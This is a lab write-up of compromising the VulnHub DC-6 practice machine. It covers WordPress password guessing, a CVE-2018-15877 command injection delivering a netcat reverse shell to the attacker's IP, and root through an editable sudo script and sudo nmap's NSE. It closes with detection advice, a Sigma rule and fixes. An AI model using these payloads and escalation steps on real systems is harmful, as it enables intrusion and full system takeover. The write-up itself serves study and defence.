---
title: "DC-6: WordPress Password Guessing to Root via a Writable Script and Sudo Nmap"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1595.002, T1110.001, T1078, T1190, T1059.004, T1552.001, T1548.003]
tools: [netdiscover, Nmap, WPScan, SearchSploit, netcat, SSH]
tags: [vulnhub, boot2root, wordpress, command-injection, password-guessing, sudo, privilege-escalation]
---

# DC-6: WordPress Password Guessing to Root via a Writable Script and Sudo Nmap

## Objective

Fully compromise DC-6 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box has one flag and needs root.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-6 (VulnHub), 192.168.56.118, mapped to `wordy` in `/etc/hosts` because the website redirects to that name

## What I did

1. Found the target with a netdiscover ARP scan, then ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc-6
   ```
   Two ports: 22 (OpenSSH 7.4p1) and 80 (Apache 2.4.25), which redirected to `http://wordy/`. Added `192.168.56.118 wordy` to `/etc/hosts`.

2. The site is a WordPress install called "Wordy". Ran WPScan for plugins, themes and users:
   ```
   wpscan --url http://wordy/ --enumerate p --enumerate t --enumerate u
   ```
   It found five users: `admin`, `graham`, `mark`, `sarah` and `jens`.

3. Built a smaller password list by keeping only the `rockyou.txt` entries that contain `k01`, then ran WPScan's password attack against all five users:
   ```
   cat /usr/share/wordlists/rockyou.txt | grep k01 > passwords.txt
   wpscan --url http://wordy/ -U users.txt -P passwords.txt
   ```
   It found one valid login, `mark`, in three minutes and about 12,500 requests.

4. Logged in to WordPress as `mark`. The dashboard includes the **Plainview Activity Monitor** plugin, whose **Tools** tab has an "IP tools" form with Convert and Lookup buttons.

5. SearchSploit listed an authenticated command injection for this plugin (CVE-2018-15877, EDB-45274): the `ip` field used by Lookup isn't sanitised. I first copied the public HTML proof of concept and adapted it as `shell.html`, then typed the payload straight into the plugin's own form:
   ```
   google.fr|nc 192.168.56.102 4444 -e /bin/bash
   ```

6. Pressing **Lookup** gave me a reverse shell as `www-data` on my netcat listener.

7. Explored `/home` as `www-data`. A first `su graham` failed because I had the password wrong. The note `/home/mark/stuff/things-to-do.txt` recorded a new user, `graham`, together with the password.

8. Logged in as `graham` over SSH from the `www-data` shell and ran `sudo -l`:
   ```
   User graham may run the following commands on dc-6:
       (jens) NOPASSWD: /home/jens/backups.sh
   ```
   `graham` could also edit that script, so he could run any command as `jens`.

9. Added `/bin/bash` as a new last line of `/home/jens/backups.sh` and ran it with `sudo -u jens /home/jens/backups.sh`. The original `tar` line failed with "Permission denied", then the new line gave me a shell as `jens`. `sudo -l` as `jens`:
   ```
   User jens may run the following commands on dc-6:
       (root) NOPASSWD: /usr/bin/nmap
   ```

10. Nmap can run scripts through the Nmap Scripting Engine (NSE), and those scripts can start other programs. Wrote a one-line script and ran it as root:
    ```
    echo "os.execute('/bin/sh')" > /tmp/root.nse
    sudo nmap --script=/tmp/root.nse
    ```
    This went straight to a root shell, confirmed with `whoami`.

11. Read `/root/theflag.txt`, the box's own congratulations message.

## What I found

Each step relied on a weakness left by the one before:

- `mark`'s WordPress password was in a public wordlist, and nothing slowed down about 12,500 attempts.
- The Plainview Activity Monitor plugin had a known command injection (CVE-2018-15877), which gave authenticated RCE once I had a login.
- `graham`'s Linux password was written in plain text in a note in `mark`'s home directory, readable by the web server account.
- A `sudo` rule let `graham` run a script as `jens`, and `graham` could edit that script. That is the same as letting him run anything as `jens`.
- A `sudo` rule let `jens` run `nmap` as root. NSE scripts can start other programs, so this is full root access.

## How I found it

**Recon and WordPress enumeration**

![ARP scan of the host-only network](images/dc6/01.png)
![nmap -A against dc-6 — SSH and Apache, vhost redirect to wordy](images/dc6/02.png)
![building a pattern-filtered password list from rockyou.txt](images/dc6/03.png)
![/etc/hosts entry for wordy](images/dc6/04.png)
![the Wordy WordPress homepage](images/dc6/05.png)
![wpscan enumerating plugins/themes — XML-RPC enabled](images/dc6/06.png)
![wpscan user enumeration — five accounts found](images/dc6/07.png)
![copying the enumerated usernames into users.txt](images/dc6/08.png)
![wpscan password attack against the five accounts](images/dc6/09.png)
![valid WordPress credential recovered for mark](images/dc6/10.png)

**Authenticated RCE via Plainview Activity Monitor**

![logging into wp-admin as mark](images/dc6/11.png)
![Activity Monitor's own audit log of the login attempts](images/dc6/12.png)
![searchsploit — Plainview Activity Monitor authenticated command injection](images/dc6/13.png)
![CVE-2018-15877 advisory and PoC details](images/dc6/14.png)
![the exploit-db PoC HTML form source](images/dc6/15.png)
![building a local shell.html targeting the live Wordy install](images/dc6/16.png)
![confirming shell.html was written to disk](images/dc6/17.png)
![shell.html opened in the browser, ready to submit](images/dc6/18.png)

**Lateral movement and privilege escalation**

![wp-admin Users list — five accounts and roles](images/dc6/19.png)
![Activity Monitor log showing mark's admin session activity](images/dc6/20.png)
![the IP tools page the exploit abuses](images/dc6/21.png)
![netcat shell caught as www-data, su to graham, finding his documented password](images/dc6/22.png)
![SSH as graham, locating the password hint under /home/mark/stuff/](images/dc6/23.png)
![sudo -l as graham — NOPASSWD on jens's backups.sh](images/dc6/24.png)
![export TERM fix before editing the script in nano](images/dc6/25.png)
![backups.sh contents before editing](images/dc6/26.png)
![running the edited script as jens via sudo](images/dc6/27.png)
![sudo -l as jens — NOPASSWD on /usr/bin/nmap](images/dc6/28.png)
![writing the NSE privesc one-liner and running nmap --script as root](images/dc6/29.png)
![root shell confirmed, flag read](images/dc6/30.png)
![root shell session, confirming flag contents](images/dc6/31.png)

## Mistakes and corrections

- **Wrong password for `graham`.** My first `su graham` failed with "Authentication failure" because the password I typed didn't match the one in the note. It worked over SSH once I had copied it correctly.
- **A broken link in my exploit form.** The address in `shell.html` had spaces where the plugin's page name needs underscores (`plainview_activity_monitor`). Using the plugin's own form was simpler and it worked.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Reconnaissance | [T1595.002 Active Scanning: Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) | WPScan against the WordPress site |
| Credential Access | [T1110.001 Brute Force: Password Guessing](https://attack.mitre.org/techniques/T1110/001/) | Filtered `rockyou.txt` list tried against WordPress |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | Logins as `mark` and `graham` with recovered passwords |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | Command injection in Plainview Activity Monitor (CVE-2018-15877) |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Reverse shell as `www-data` |
| Credential Access | [T1552.001 Unsecured Credentials: Credentials In Files](https://attack.mitre.org/techniques/T1552/001/) | Password in `things-to-do.txt` |
| Privilege Escalation | [T1548.003 Abuse Elevation Control Mechanism: Sudo and Sudo Caching](https://attack.mitre.org/techniques/T1548/003/) | `sudo` rules for `backups.sh` and `nmap` |

## Detection

- **WordPress password attack:** a burst of failed logins from one source across a fixed set of usernames. The Activity Monitor plugin's own log recorded it clearly, including the `WPScan` User-Agent. An attacker can change the User-Agent, so the failure rate per source is the more reliable signal.
- **Plugin command injection (CVE-2018-15877):** a `POST` to `wp-admin/admin.php?page=plainview_activity_monitor&tab=activity_tools` with an `ip` value that contains `|`, `;` or a command name. The value is in the POST body, so this needs a WAF or application logging.
- **Reverse shell:** `www-data` starting `nc` or a shell.
- **Editable script in a sudo rule:** compare every script named in sudoers with its file permissions. The user who may run it must not be able to change it.
- **Nmap escalation:** `sudo nmap --script=` with a script from `/tmp` or a home directory, followed by a shell under the `nmap` process.

Example Sigma rule for the Nmap escalation. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Shell Spawned by Nmap
id: df9c98c6-7486-4dfa-80da-24eb1929113a
status: experimental
description: Detects nmap starting a shell, as in abuse of a sudo rule through the Nmap Scripting Engine.
tags:
    - attack.privilege-escalation
    - attack.t1548.003
logsource:
    category: process_creation
    product: linux
detection:
    selection:
        ParentImage|endswith: '/nmap'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
    condition: selection
falsepositives:
    - NSE scripts that run a shell on purpose (allow-list them by script path)
level: high
```

## Fix/remediation

- Update or remove Plainview Activity Monitor. CVE-2018-15877 was fixed in version 20180826.
- Limit WordPress login attempts, use MFA, and check passwords against a breached-password list.
- Don't store passwords in notes, and keep home directories unreadable to the web server account.
- Make any script named in a `sudo` rule owned by root and not writable by the user who may run it.
- Remove the `nmap` rule from sudoers. GTFOBins documents how it leads to a root shell.

## Tools used

netdiscover, Nmap (for recon and later for the escalation), WPScan, SearchSploit, netcat, SSH and nano.

---

[← DC-5](lab-dc5.md) · [All EH practical exam prep labs](README.md) · [DC-7 →](lab-dc7.md)
